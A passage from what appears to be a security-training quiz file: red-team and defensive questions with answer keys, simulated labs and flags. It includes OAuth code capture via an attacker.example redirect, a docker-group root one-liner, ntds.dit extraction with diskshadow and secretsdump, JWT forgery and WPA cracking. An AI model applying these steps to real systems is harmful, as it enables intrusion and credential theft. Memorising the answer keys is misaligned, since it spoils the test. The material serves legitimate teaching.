        "Recompile the app from the Play Store with the pin stripped out — no re-signing is needed for personal testing.",
        "Install a user CA on the device — OkHttp prioritizes user CAs over its own pinner when the network is untrusted.",
        "Downgrade the device to Android 5, where certificate pinning is not enforced by the OS.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Pinning is an app-layer control, so the defeat is app-layer instrumentation: Frida intercepts the pin check (or the crypto boundary beneath it) in the running process. The boundary is preconditions — you need frida-server under root, or to inject a gadget via repackaging — and native-layer pins require hooking at the JNI boundary, not just the Java TrustManager. User CAs never override an explicit pinner, and OS version is irrelevant to an application's own pin logic.",
      },
    },
    // ---- Q19 SCENARIO: deconfliction ----
    {
      idx: 19,
      type: "scenario",
      domain: "Leadership & GRC",
      points: 20,
      prompt: "HANDS-ON — Deconflict the SOC alert queue against the red team activity log.",
      scenario: {
        brief:
          "You are the engagement lead on the Kastellan assessment. At the 22:30 sync, the client's SOC pastes their alert queue into the deconfliction channel and asks which events are yours. The red team ops log and the SOC queue are below (all times UTC).",
        artifacts: [
          {
            name: "red team ops log",
            body:
              "21:02  web lane    ssh as deploy to webapp-prod-03 from jump 10.20.90.7\n" +
              "21:03  web lane    webshell artifact planted (authorized, evidence-tagged)\n" +
              "21:40  AD lane     ADCS ESC1 test against ca-01 from 10.20.90.7\n" +
              "22:15  soceng lane send window 2 opened (email lures only, no payloads)\n" +
              "22:28  soceng lane send window 2 closed",
          },
          {
            name: "SOC alert queue",
            body:
              "21:05  ALERT  webapp-prod-03: successful publickey auth as deploy from 10.20.90.7\n" +
              "       note: deconfliction channel says expected (red team web lane)\n" +
              "21:47  ALERT  db-prod-01: successful publickey auth as backup from 203.0.113.77\n" +
              "       note: no matching entry in the red team plan\n" +
              "22:16  ALERT  mail gateway: 3 look-alike domains used in lures\n" +
              "       note: expected (soceng window 2)\n" +
              "22:19  ALERT  ca-01: certificate template request anomaly from 10.20.90.7\n" +
              "       note: deconfliction channel says expected (red team AD lane)",
          },
        ],
        task:
          "One of these alerts most likely represents a real intrusion rather than assessment activity. Provide the source IP address of that unexplained session.",
        format: "IPv4 address.",
      },
      answer: {
        type: "input", accepted: ["203.0.113.77"],
        explain:
          "Every red-team action in the ops log originates from the authorized jump host 10.20.90.7, and each matching SOC alert carries a deconfliction note. The 21:47 alert is a publickey logon as 'backup' to a database server from an external address that appears nowhere in the plan, in a subnet (TEST-NET) no assessment component uses — that is the escalation: treat it as an unknown intrusion, preserve evidence, and open the incident process while the assessment continues. Deconfliction discipline (shared identifiers, planned source IPs, timestamped ops logs) is what makes this decision defensible in the debrief.",
      },
    },
    // ---- Q20 OAuth redirect_uri prefix check ----
    {
      idx: 20,
      type: "mcq",
      domain: "Web Exploitation",
      points: 10,
      prompt:
        "The Kastellan SSO client validates OAuth redirects like this:\n\nif (!redirectUri.startsWith(\"https://app.kastellan.test\")) throw new Error(\"bad redirect\");\n\nAuthorization code flow. Which registered redirect_uri captures the code for you?",
      options: [
        "https://app.kastellan.test.attacker.example/cb — the raw prefix check passes because your domain merely suffixes the victim's hostname string, and the AS delivers the code to your origin.",
        "https://app.kastellan.test:9443/cb — adding a port makes the string unequal to any registered URI, so the AS drops the check.",
        "http://app.kastellan.test/cb — authorization servers accept scheme downgrades on redirect validation.",
        "https://APP.KASTELLAN.TEST/cb — DNS case-folding resolves uppercase hostnames to the attacker's server.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "String-prefix validation over a URL is not origin validation: attacker.example registrable domain simply reuses the victim hostname as a subdomain string, and startsWith happily approves it. The fix is exact-match against the registered list (or parse-and-compare of scheme/host/port). The port variant passes the naive check too but delivers the code to the legitimate host's port, which the attacker does not control; http fails the https prefix; and DNS case is irrelevant — uppercase resolves identically.",
      },
    },
    // ---- Q21 rolling-code RollJam ----
    {
      idx: 21,
      type: "mcq",
      domain: "Wireless & Physical",
      points: 10,
      prompt:
        "The client's vehicle gate uses a 315 MHz rolling-code remote. Your SDR rig jams the receiver's band, the victim presses the remote once (you record the transmission while the gate stays shut), then you stop jamming and the victim presses it again — the gate opens. What do you hold at the end, and why will the gate open for you later?",
      options: [
        "The first code. The receiver never saw the first press (it was jammed) and rolled its counter only on the second, so the code you recorded is still 'next-valid' from the receiver's perspective — replaying it later triggers the gate.",
        "The second code, because jamming forces the remote to retransmit the same code twice.",
        "Both codes, and the receiver's counter resets when it detects the jamming pattern.",
        "Nothing usable — once the newer code was accepted, every older code is invalidated permanently.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "This is Samy Kamkar's RollJam: the counter lives in the receiver, so blocking the first transmission desynchronizes victim from receiver — the captured first code remains the next expected one. Replay opens the gate once; with two captured codes you can keep one permanently valid. Mitigations are rolling codes with time-window validation, challenge-response over keeloq-style crypto with resync limits, or RF receivers that fail closed on detected jamming.",
      },
    },
    // ---- Q22 SCENARIO: phishing header forensics ----
    {
      idx: 22,
      type: "scenario",
      domain: "Social Engineering",
      points: 20,
      prompt: "HANDS-ON — Determine what happened to this 'CEO' email and the one policy change that stops it.",
      scenario: {
        brief:
          "A finance user received a wire-fraud email appearing to come from the CEO of Kastellan. The mail gateway released it to the inbox. You have the headers and the domain's DNS records.",
        artifacts: [
          {
            name: "email headers (excerpt)",
            body:
              "Received: from mail-bulk-9.host.example (unknown [198.51.100.77])\n" +
              "        by mx.kastellan.test with SMTP id 4f2a91; Thu, 12 Jun 2025 08:39:02 +0000\n" +
              "From: \"Ingrid Voss (CEO)\" <ingrid.voss@kastellan.test>\n" +
              "Reply-To: ingrid.voss.ceo@billing-external.example\n" +
              "Subject: URGENT - supplier payment before the wire cutoff\n" +
              "Authentication-Results: mx.kastellan.test;\n" +
              "        spf=softfail (domain of 198.51.100.77 does not designate permission) smtp.mailfrom=billing-external.example;\n" +
              "        dkim=none;\n" +
              "        dmarc=fail (p=none) header.from=kastellan.test",
          },
          {
            name: "DNS (kastellan.test)",
            body:
              "kastellan.test.        TXT \"v=spf1 ip4:10.20.1.0/24 include:_spf.kastellan.test -all\"\n" +
              "_dmarc.kastellan.test. TXT \"v=DMARC1; p=none; rua=mailto:dmarc@kastellan.test\"",
          },
        ],
        task:
          "Name the single DNS policy change that would have stopped this delivery at the gateway.",
        format: "One-line policy change (record type and value).",
      },
      answer: {
        type: "input", accepted: ["p=reject", "dmarc p=reject", "p=quarantine", "dmarc p=quarantine"],
        explain:
          "The mail failed both SPF (the sending IP is not designated) and DMARC alignment (the From: is kastellan.test but authentication never passes), yet the DMARC record's p=none instructs receivers to take no action — which is why the gateway released it. Raising the policy to p=reject (or at minimum p=quarantine) makes that same failure terminal at every DMARC-enforcing receiver. Note the secondary tells an awareness program should cover: off-domain Reply-To and the display-name spoof, neither of which is authenticated by SPF/DKIM/DMARC.",
      },
    },
    // ---- Q23 PassRole Lambda privesc ----
    {
      idx: 23,
      type: "mcq",
      domain: "Cloud & Container",
      points: 10,
      prompt:
        "In the Kastellan AWS account your compromised IAM user has exactly three permissions: iam:PassRole, lambda:CreateFunction and lambda:InvokeFunction. The role 'rds-maintenance' trusts the lambda service and carries secretsmanager:GetSecretValue and rds:*. How do you escalate?",
      options: [
        "Create a Lambda whose execution role is rds-maintenance — PassRole lets you attach a role you could never assume, and CreateFunction means your code runs under it: the function simply reads the RDS master credentials from Secrets Manager and returns them, so the role's permissions were exercised without you ever holding them.",
        "Call sts:AssumeRole on rds-maintenance directly — PassRole transitively grants assumption rights over any role it can pass.",
        "Call iam:AttachRolePolicy to attach rds-maintenance to your own user, since roles and users are interchangeable principals.",
        "You cannot escalate — PassRole only validates that policies reference existing roles.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "PassRole escalation is a delegation confusion: the permission governs which roles you may hand to a service, and paired with a code-execution service (Lambda, and classically EC2/Glue/CodeCatalyst) your code inherits the role you passed. The detection is CloudTrail: iam:PassRole on a sensitive role followed by CreateFunction by the same principal. Passing is not assuming (no sts:AssumeRole grant exists), and role-trust policies do not attach roles to users.",
      },
    },
    // ---- Q24 hollowing detection ----
    {
      idx: 24,
      type: "mcq",
      domain: "Purple Ops",
      points: 10,
      prompt:
        "The purple lane is building coverage for T1055.012 (Process Hollowing). Which telemetry pairing actually catches a real hollowing event rather than the noise around it?",
      options: [
        "Process-access plus image-integrity telemetry: a legitimately named process (e.g., svchost.exe) starts from an unusual parent in a suspended/odd state, and the EDR's memory scan then finds a PE header in a region that does not match the process's mapped image — the section/image-path mismatch is the discriminator.",
        "A single 4688 process-creation event for svchost.exe — hollowing always begins with svchost, so the name alone suffices.",
        "Disk artifacts: the payload's filename, because hollowing always writes the payload to disk before injection.",
        "A network flow to a CDN immediately afterwards — hollowing requires a download stage by definition.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Hollowing is an in-memory substitution: suspend a legitimate image, unmap/overwrite its sections, resume — so the durable signal is the disagreement between what the process claims to be (PEB image path, original section) and what its memory contains. Single-event name matching (svchost) is the textbook false-positive generator, the payload often never touches disk, and while download stages are common they belong to a different technique's detection (T1105).",
      },
    },
    // ---- Q25 PRACTICAL: static crackme ----
    {
      idx: 25,
      type: "practical",
      domain: "Binary & RE",
      points: 30,
      prompt: "PRACTICAL LAB — static defeat of a vendor license checker on the reversing station.",
      practical: {
        brief:
          "The client's fleet imaging tooling ships a vendor license checker (ELF, statically linked, stripped), and your lead wants proof it can be defeated statically before the contract negotiation. The reversing station has the binary, the vendor's own analysis SOP from a previous case, and the previous analyst's shell history.",
        task:
          "Analyze the license checker statically per the case SOP and recover the vendor's embedded build master key.",
        format: "rtd{snake_case_words}",
        env: {
          host: "re-lab-01",
          user: "analyst",
          os: "linux",
          motd: "RedTeamDeck range — reversing station (simulated)",
          files: {
            "/home/analyst/case/kastellan-license-check":
              "ELF 64-bit LSB executable, x86-64, statically linked, stripped, 742KiB\n" +
              "(binary blob — do not cat; use the tools per the SOP)",
            "/home/analyst/case/sop.md":
              "VENDOR CRACKME SOP (from the previous analyst):\n" +
              "1. strings /home/analyst/case/kastellan-license-check\n" +
              "   (vendor strings are KSTL-tagged — scan the whole output)\n" +
              "2. objdump -d -M intel /home/analyst/case/kastellan-license-check\n" +
              "   (the validate routine uses a ptrace anti-debug guard before the key compare)\n" +
              "3. Every release ships a 'build master key' compiled in for the vendor's own QA —\n" +
              "   recovering it is the case deliverable. Log it in the platform's rtd{...} format.",
            "/home/analyst/case/vendor-notes.md":
              "vendor README (leaked with the image):\n" +
              "- license format: 14 chars, [A-Z0-9-], validated locally against a compiled-in master\n" +
              "- QA builds embed the master so the vendor bench can validate any install\n" +
              "- the master is clearly tagged in the binary's string table",
            "/home/analyst/.bash_history":
              "cd /home/analyst/case\n" +
              "cat sop.md\n" +
              "file kastellan-license-check\n" +
              "# next: strings pass, then objdump the validate routine",
          },
          commands: {
            "strings":
              "KSTL-CHK v4.2\n" +
              "license: %s\n" +
              "usage: kastellan-license-check <serial>\n" +
              "validate: comparing serial against build master\n" +
              "license accepted (vendor QA)\n" +
              "license rejected\n" +
              "KSTL-MASTER rtd{rodata_master_key} (vendor QA key - strip before GA)\n" +
              "/lib64/ld-linux-x86-64.so.2\n" +
              "GCC: (Ubuntu 11.4.0) 11.4.0\n" +
              "__libc_start_main\n" +
              "ptrace\n" +
              "_exit",
            "objdump":
              "0000000000401169 <validate>:\n" +
              "  401169:  call   4010a0 <ptrace@plt>     ; PTRACE_TRACEME anti-debug guard\n" +
              "  40116e:  test   eax, eax\n" +
              "  401170:  js     401210 <debug_exit>\n" +
              "  401176:  lea    rdi, [rip+0xe9a]        ; argv[1] serial buffer\n" +
              "  40117d:  mov    rcx, 0xe                ; 14 bytes\n" +
              "  401184:  movzx  eax, byte [rdi]\n" +
              "  401188:  xor    eax, 0x2a               ; per-byte transform\n" +
              "  40118b:  cmp    al, byte [rsi]          ; compare to .rodata table\n" +
              "  40118d:  jne    401220 <reject>\n" +
              "  40118f:  inc    rdi\n" +
              "  401190:  inc    rsi\n" +
              "  401191:  dec    rcx\n" +
              "  401192:  jnz    401184\n" +
              "  401194:  lea    rdi, [rip+0xf31]        ; \"license accepted (vendor QA)\"\n" +
              "  ; .rodata 0x402040: 61 79 7e 66 07 7c 13 78 18 07 1e 7b 1d 67",
          },
        },
      },
      answer: {
        type: "input", accepted: ["rtd{rodata_master_key}"],
        explain:
          "The strings pass over the stripped binary exposes the vendor's own QA tag — the build master key compiled into every release — exactly as the leaked vendor README promised. The disassembly confirms the design: a ptrace guard (PTRACE_TRACEME fails when a debugger is attached), then a 14-byte XOR-0x2A transform compared against the .rodata table, so the same master can be reconstructed arithmetically from the bytes at 0x402040 if the strings pass had been scrubbed. Static defeat requires no execution, which is what the lead wanted for the negotiation evidence.",
      },
    },
    // ---- Q26 LSASS access detection ----
    {
      idx: 26,
      type: "mcq",
      domain: "Defensive Ops",
      points: 10,
      prompt:
        "You are choosing the highest-fidelity signal for LSASS credential-dumping attempts (T1003.001) across a fleet of Windows servers. Which pairing do you deploy?",
      options: [
        "Sysmon EID 10 (ProcessAccess) with TargetImage ending in lsass.exe and GrantedAccess including 0x1010 (PROCESS_VM_READ | PROCESS_QUERY_INFORMATION) from processes that are not the sanctioned EDR — with Windows 4656/4663 object-access auditing as a fallback where Sysmon is not deployed and SACLs on LSASS are feasible.",
        "Security 4720 (account created) events on the same host within five minutes of any lsass.exe access.",
        "Sysmon EID 1 process creation filtered on the image name mimikatz.exe — name matching is sufficient because attackers never rename tools.",
        "Application-log events from VSSVC, because volume shadow copies are a prerequisite for reading LSASS.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "LSASS dumping is a process-memory read, and Sysmon's ProcessAccess event exposes exactly that: target image lsass.exe, an access mask containing VM_READ (0x10) — typically 0x1010 — and a source image you can allow-list. Tool-name matching dies on the first rename or on LOLBin/injected approaches, account creation is unrelated, and VSS copies are only one (optional) acquisition path. Attackers defeat the rule by using handles with masks that still read memory, so mature shops also enable LSASS protected mode (RunAsPPL) as a prevention layer.",
      },
    },
    // ---- Q27 mobile interception toolbox ----
    {
      idx: 27,
      type: "multi",
      domain: "Mobile",
      points: 10,
      prompt:
        "You are briefing juniors on intercepting a hardened Android app's traffic (certificate pinning plus root detection). Which THREE statements are accurate?",
      options: [
        "On a rooted device, Frida can hook the TLS path — TrustManager, OkHttp's pinner, or the native SSL_read/SSL_write boundary — so the proxy sees cleartext even when the pin is enforced in C++; hooking at the native boundary catches apps that double-validate below the JVM.",
        "On a non-rooted device you can repackage the APK — patch the network security config or remove the pin, re-sign with your own key, and install — which works but is detectable by signature and integrity checks.",
        "Objection automates the common pinning bypasses (for example the 'android sslpinning bypass' module) and can inject a Frida gadget into a repackaged APK for non-rooted devices.",
        "Installing a user CA is sufficient on Android 7+ for all apps, because user certificates have been trusted by default since Nougat.",
        "TLS 1.3 made pinning obsolete, so proxies now intercept transparently without any patching.",
      ],
      answer: {
        type: 'multi', idxs: [0, 1, 2],
        explain:
          "The three real paths are runtime hooking (rooted), repackaging (non-rooted, detectable), and tooling that combines them (objection's modules and gadget injection). The user-CA statement is exactly backwards — since Nougat, user CAs are untrusted unless the app opts in, which is the whole reason the config-patch step exists in repackaging. TLS version has no bearing on an application's own pin validation.",
      },
    },
    // ---- Q28 severity vs business impact ----
    {
      idx: 28,
      type: "mcq",
      domain: "Leadership & GRC",
      points: 10,
      prompt:
        "Drafting the Kastellan report: your finding is an unauthenticated SSRF on the external payments API (CVSS 3.1 base 8.6). Chaining it yields the instance role's cloud credentials, which read the payment processor's secrets. The client's risk register forces a single severity word. Which justification is defensible for a CRITICAL rating?",
      options: [
        "The chain crosses an unauthenticated external boundary into cloud credential theft against the payment path — chained impact plus business context (payment processing) justifies an environmental severity raise above the base score; the report shows the chain, not just the vector, and notes the CVSS base alongside the contextual rating.",
        "CVSS base 8.6 already rounds up to critical, so no justification is needed.",
        "Severity must follow the scanner's label — an SSRF is a medium-class finding regardless of chaining, because the register averages by weakness class.",
        "Rate it high and mention the chain verbally in the debrief, so the register never shows more criticals than last year.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Mature programs rate severity on chained, contextual impact: external + unauthenticated + credential theft + payment-path blast radius is critical even when the base vector alone says high (8.6 is High, not Critical — 9.0 is the threshold, making the 'already critical' option technically wrong too). The professional move is documenting the chain explicitly and recording the contextual rating with the CVSS base for traceability. Suppressing severity to trend nicely is reporting fraud.",
      },
    },
    // ---- Q29 SCENARIO: JWT algorithm confusion ----
    {
      idx: 29,
      type: "scenario",
      domain: "Web Exploitation",
      points: 20,
      prompt: "HANDS-ON — Work out how to forge an admin token from the auth middleware and a live token.",
      scenario: {
        brief:
          "The helpdesk portal's session API uses JWTs. You have the auth middleware source (from the client's repo access granted to the assessment) and a token captured from your own low-privilege login.",
        artifacts: [
          {
            name: "auth middleware (Node)",
            body:
              "const jwt   = require('jsonwebtoken');\n" +
              "const fs    = require('fs');\n" +
              "const pubKey = fs.readFileSync('keys/jwks.pem');  // RSA public key, also served at /jwks\n" +
              "\n" +
              "function verifySession(req, res, next) {\n" +
              "  const token = (req.headers.authorization || '').slice(7);\n" +
              "  try {\n" +
              "    req.session = jwt.verify(token, pubKey);   // note: no algorithms allowlist\n" +
              "    next();\n" +
              "  } catch (e) {\n" +
              "    res.status(401).json({ error: 'invalid session' });\n" +
              "  }\n" +
              "}",
          },
          {
            name: "captured token (decoded)",
            body:
              "header:  { \"alg\": \"HS256\", \"typ\": \"JWT\" }\n" +
              "payload: { \"sub\": \"1163\", \"role\": \"user\", \"exp\": 1750089600 }\n" +
              "\n" +
              "(server roles observed so far: \"user\", \"admin\" — admin grants /api/v1/admin/* routes)",
          },
        ],
        task:
          "Explain how you would forge an admin token, and name the vulnerability class you are exploiting.",
        format: "Vulnerability class name (short).",
      },
      answer: {
        type: "input", accepted: ["key confusion", "algorithm confusion", "jwt algorithm confusion", "rs256 hs256 key confusion", "algorithm substitution"],
        explain:
          "The verify call has no algorithms allowlist, so the attacker picks HS256 and signs a forged {role: admin} token using the RSA PUBLIC key (fetched from /jwks) as the HMAC secret — the server happily verifies HMAC with a key that was never secret. That is algorithm (key) confusion, the classic JWT failure mode; the fixes are pinning algorithms: ['RS256'] and never feeding public keys to HMAC verification. Note the derived impact: the forgery requires no password — it is a pure privilege-escalation primitive on the session layer.",
      },
    },
    // ---- Q30 SeBackupPrivilege escalation ----
    {
      idx: 30,
      type: "mcq",
      domain: "Network & AD",
      points: 10,
      prompt:
        "whoami /priv on KASTELLAN-SQL-01 shows SeBackupPrivilege and SeRestorePrivilege for your user, who is a member of the domain Backup Operators group. The box can reach the DC over SMB, but you hold no admin rights anywhere. Which combination extracts the domain's password hashes?",
      options: [
        "A diskshadow script (set context persistent; begin backup; add volume C:; create; expose) to snapshot the DC's drive, then robocopy /B to copy Windows\\NTDS\\ntds.dit and the SYSTEM hive with backup semantics — SeBackup bypasses the file ACLs over SMB — followed by offline extraction with secretsdump.",
        "mimikatz sekurlsa::logonpasswords on the SQL box, because SeBackup caches every domain logon's credentials locally for restore purposes.",
        "The PrintNightmare driver-load path, since SeBackupPrivilege also authorizes printer driver installation by default.",
        "Write a new SPN onto the SQL service account, because SeRestorePrivilege grants directory-object write rights on the domain.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Backup Operators is one of the most abused 'non-admin' domain groups: its privileges are evaluated on whatever host the token is presented to, so domain membership means SeBackup applies on the DC too. diskshadow plus robocopy /B (or the classic esentutl /y /vss) pulls ntds.dit and SYSTEM with the ACL bypass, and secretsdump finishes offline. LSASS dumping on the SQL box yields only local logons, SeBackup says nothing about driver loads, and SeRestore does not translate into directory writes.",
      },
    },
    // ---- Q31 persuasion principle stacking ----
    {
      idx: 31,
      type: "mcq",
      domain: "Social Engineering",
      points: 10,
      prompt:
        "Transcript from an authorized vishing assessment of Kastellan finance:\n\n\"It's Marco from the service desk — Dana cleared this with me this morning, and she said you're the only one with the approver role. The migration slot closes at 17:00 today; if we miss it, your team's mailboxes move last and you'll be without archive access over close. I'll let Dana know you handled it the moment you approve.\"\n\nWhich persuasion structure is the caller stacking?",
      options: [
        "Authority (borrowed credibility from a named manager) plus scarcity/urgency (artificial deadline and loss framing), closed with a commitment-and-consistency hook ('I'll let Dana know you handled it').",
        "Reciprocity — the caller offers to handle the migration on the target's behalf first.",
        "Liking — the caller mirrors the target's speech patterns and references shared history from a prior call.",
        "Social proof — the caller lists other finance staff who already approved the same change.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "The caller fabricates authorization (Dana), compresses the decision window with a deadline and a loss frame, and pre-commits the target to a public action — three levers that each short-circuit a different verification instinct. None of the other levers is materially present: nothing is given (no reciprocity), no similarity claims are made (no liking), and no peers are cited (no social proof). Training debriefs should teach staff to route authority claims and deadlines to an out-of-band check, which dissolves all three levers at once.",
      },
    },
    // ---- Q32 docker group equals root ----
    {
      idx: 32,
      type: "mcq",
      domain: "Cloud & Container",
      points: 10,
      prompt:
        "Post-exploitation on a Kastellan build agent: your shell user sits in the docker group. Why is this effectively root on the host, and what is the one-line proof of concept?",
      options: [
        "The Docker daemon (dockerd) runs as root and fully trusts clients of /var/run/docker.sock — `docker run -v /:/host -it alpine sh` mounts the host filesystem into a container you control, giving root-level read/write, SSH key theft, and further host escapes via setuid binaries.",
        "Docker group members can read dockerd's own root password from /var/log/docker.log, which is world-readable by default.",
        "The docker group is wired to a polkit rule that grants passwordless sudo whenever the docker CLI is invoked.",
        "It only grants root inside containers, and container root is fully isolated from the host by default namespaces.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "The socket is the privilege boundary, not the group file: any client the daemon accepts can ask root to build, mount and run anything, so group membership is host-root-equivalent (documented behavior, which is why CI agents get rootless alternatives like podman or socket-proxy front ends). The 'only container root' answer forgets that -v /:/host, --privileged and similar flags are privileged requests the root daemon happily fulfills.",
      },
    },
    // ---- Q33 continuous purple program ----
    {
      idx: 33,
      type: "mcq",
      domain: "Purple Ops",
      points: 10,
      prompt:
        "Kastellan's CISO asks what separates a continuous purple program from the annual red-team exercise they already buy. Which answer is correct?",
      options: [
        "A tight, repeated loop: execute technique-level tests (atomics or live red lanes), capture which detections actually fired, convert gaps into engineering tickets with owners and due dates, and re-test after fixes — coverage tracked as a living metric (for example DeTT&CT-style heatmaps) instead of a yearly PDF.",
        "Purple means the red team runs while the blue team watches the same screen — the color of the engagement, not its cadence.",
        "It replaces red-team exercises with vulnerability scanners so detections can be tuned weekly against CVE data.",
        "It is a certification exercise where the blue team must catch the red team or the engagement fails.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "The differentiator is the feedback loop and its artifact: tests exist to generate detection evidence, gaps become owned engineering work, and coverage is measured continuously rather than rediscovered annually. The adversarial creativity of a red engagement still matters — it feeds the test backlog — but without the loop and the metric, a joint exercise is theater, not a program.",
      },
    },
    // ---- Q34 krbtgt double reset ----
    {
      idx: 34,
      type: "mcq",
      domain: "Defensive Ops",
      points: 10,
      prompt:
        "You confirmed DA-level compromise at Kastellan, including a DCSync of the krbtgt hash. The identity team schedules a single krbtgt password reset and considers the golden-ticket risk closed. What do you tell them?",
      options: [
        "Reset twice, spaced by at least the replication interval and verified across every DC — AD retains the previous krbtgt key material after the first reset, so golden tickets minted from the stolen hash survive one reset and only die after the second.",
        "One reset is sufficient — the krbtgt key rotates automatically on every DC reboot anyway.",
        "No krbtgt action is needed if all Domain Admin passwords change, because golden tickets require a current DA credential to use.",
        "Reset krbtgt on the PDC emulator only; the other DCs inherit the new key at the next health check.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Golden tickets are TGTs signed with the krbtgt key — the attacker needs no live account, only the key they already stole. Because AD keeps the current and previous key versions for krbtgt, a single reset leaves the stolen key valid for validation until the second reset burns both versions; the spaced schedule matters so replication completes and no DC still accepts the old key. This is the canonical IR step after any DA/krbtgt compromise, alongside credential resets and detection retro-hunts for forged TGT use.",
      },
    },
    // ---- Q35 PRACTICAL: WPA crack + survey rig pivot ----
    {
      idx: 35,
      type: "practical",
      domain: "Wireless & Physical",
      points: 30,
      prompt: "PRACTICAL LAB — crack the guest WLAN capture and pivot to the rig's companion controller.",
      practical: {
        brief:
          "You are on the wireless lane with the capture rig at your desk: a 4-way handshake captured from the Kastellan guest network, the rig's wordlist, and the previous operator's SOP. Crack the passphrase, then pivot from the rig to the companion AP controller where the badge-door recon survey from the physical lane is staged, and recover the lane marker.",
        task:
          "Crack the guest WPA2 passphrase using the rig's wordlist per the SOP, pivot to the controller over SSH, and recover the badge-door survey marker.",
        format: "rtd{snake_case_words}",
        env: {
          host: "wlan-rig-01",
          user: "op",
          os: "linux",
          motd: "RedTeamDeck range — wireless capture rig (simulated)",
          files: {
            "/home/op/captures/handshake-02.cap":
              "802.11 PCAP capture (2.1MiB)\n" +
              "BSSID FC:EC:DA:9C:77  ESSID 'KSTL-GUEST'  CH 11  WPA2-CCMP-PSK\n" +
              "4-way handshake frames 2041-2048 (EAPOL-Key, client 6C:19:8F:2B:73:01)",
            "/home/op/captures/sop.md":
              "WIRELESS RIG SOP:\n" +
              "1. Crack the capture against the rig wordlist:\n" +
              "   aircrack-ng /home/op/captures/handshake-02.cap -w /usr/share/wordlists/rig-wpa.txt\n" +
              "2. The companion controller for the lane is ap-ctrl-01 (10.20.88.5).\n" +
              "   Pivot from the rig: ssh op@ap-ctrl-01\n" +
              "3. Survey reports live on the controller under /home/op/survey.",
            "/home/op/captures/rig-inventory.txt":
              "rig inventory:\n" +
              "- wlan0mon: Atheros AR9271 (monitor mode)\n" +
              "- wordlists: /usr/share/wordlists/rig-wpa.txt (client-supplied passphrase set)\n" +
              "- controller: ap-ctrl-01 hosts the survey lane reports (badge-door recon)",
            "/home/op/.bash_history":
              "airodump-ng wlan0mon -c 11 --bssid FC:EC:DA:9C:77 -w /home/op/captures/handshake-02\n" +
              "cat /home/op/captures/sop.md\n" +
              "# next: aircrack-ng pass, then the survey pivot",
          },
          commands: {
            "aircrack-ng":
              "Opening /home/op/captures/handshake-02.cap\n" +
              "Read 4821 packets.\n" +
              "\n" +
              "   #  BSSID             ESSID        Encryption\n" +
              "   1  FC:EC:DA:9C:77    KSTL-GUEST   WPA (1 handshake)\n" +
              "\n" +
              "Choosing first network as target.\n" +
              "\n" +
              "[00:00:04] 21854 keys tested (5310.2 k/s)\n" +
              "\n" +
              "                         KEY FOUND! [ springbreak2025 ]\n" +
              "\n" +
              "Quitting aircrack-ng...",
          },
          systems: [
            {
              host: "ap-ctrl-01",
              user: "op",
              os: "linux",
              motd: "Lane AP controller — survey staging (simulated)",
              files: {
                "/home/op/survey/README.md":
                  "survey lane (physical) staging area\n" +
                  "- badge-door recon reports final copies live in ./final/\n" +
                  "- north-gate controller survey: complete",
                "/home/op/survey/final/north-gate-report.md":
                  "NORTH GATE — badge controller recon (final)\n" +
                  "- reader: Wiegand 26-bit, facility code 0x1A\n" +
                  "- badges: 125kHz prox (no mutual auth) — cloneable with Proxmark\n" +
                  "- recommendation memo queued for the client\n" +
                  "LANE MARKER (for the engagement log): rtd{wpa_crack_badge_recon}",
                "/home/op/survey/scratch-notes.txt":
                  "scratch:\n" +
                  "- guest WLAN PSK is weak (cracked in <1 min on the rig)\n" +
                  "- badge-door report references physical lane findings only",
              },
            },
          ],
        },
      },
      answer: {
        type: "input", accepted: ["rtd{wpa_crack_badge_recon}"],
        explain:
          "The rig SOP chains the lane: aircrack-ng against the captured 4-way handshake cracks the guest passphrase (springbreak2025 — a client-supplied wordlist hit), proving the guest PSK's weakness for the report. The pivot then lands on the AP controller, where the physical lane's final badge-door survey is staged, and its engagement log marker is the deliverable. The chain mirrors real cross-lane work: wireless access as the transport, physical-recon findings as the payload.",
      },
    },
    // ---- Q36 Android overlay + accessibility abuse ----
    {
      idx: 36,
      type: "mcq",
      domain: "Mobile",
      points: 10,
      prompt:
        "Building the client's mobile threat model from an Android banking-trojan family report: the malware requests SYSTEM_ALERT_WINDOW (draw over other apps) and binds an AccessibilityService. What does that pair actually enable?",
      options: [
        "Drawing phishing overlays over the real banking app's login screens (harvesting credentials without ever exploiting the bank's app), while the accessibility service reads on-screen content and notifications — including OTP SMS — and performs gestures, effectively scripting the UI past many app-level defenses.",
        "Root access via the accessibility daemon, which executes as SYSTEM_UID.",
        "Transparent TLS interception of the banking app by rendering over its WebView.",
        "Exfiltration restricted to SMS, because accessibility services cannot invoke network APIs.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Overlay + accessibility is the classic Android banker pattern: no exploit needed, only abused user-granted permissions. The overlay defeats visual trust (users type into what looks like their bank), and the accessibility service is a screen-reader-grade primitive — it observes events, reads text, and injects taps. Mitigations are on the platform side (Play Protect, overlay restrictions for sensitive apps, accessibility grant monitoring by MDM) and on the bank side (detect accessibility-enabled sessions, offer hardened auth flows).",
      },
    },
    // ---- Q37 board-level risk communication ----
    {
      idx: 37,
      type: "multi",
      domain: "Leadership & GRC",
      points: 10,
      prompt:
        "You are rehearsing the board presentation for the Kastellan engagement. Which THREE choices strengthen how risk lands with a board audience?",
      options: [
        "Lead each major finding with business impact and likely financial/legal exposure, framed in the client's own risk language rather than in tool output.",
        "Show control coverage mapped to ATT&CK so the board sees where one investment retires an entire technique class instead of one instance.",
        "Include the full exploit code and your internal tooling names in the board pack, to prove technical rigor.",
        "Bring cross-engagement metrics — repeat findings, time-to-remediate, detection coverage trend — so the board can judge program trajectory, not just this engagement.",
        "Open with the exotic evasion tricks the operators used, since novelty is what executives remember and reward.",
      ],
      answer: {
        type: 'multi', idxs: [0, 1, 3],
        explain:
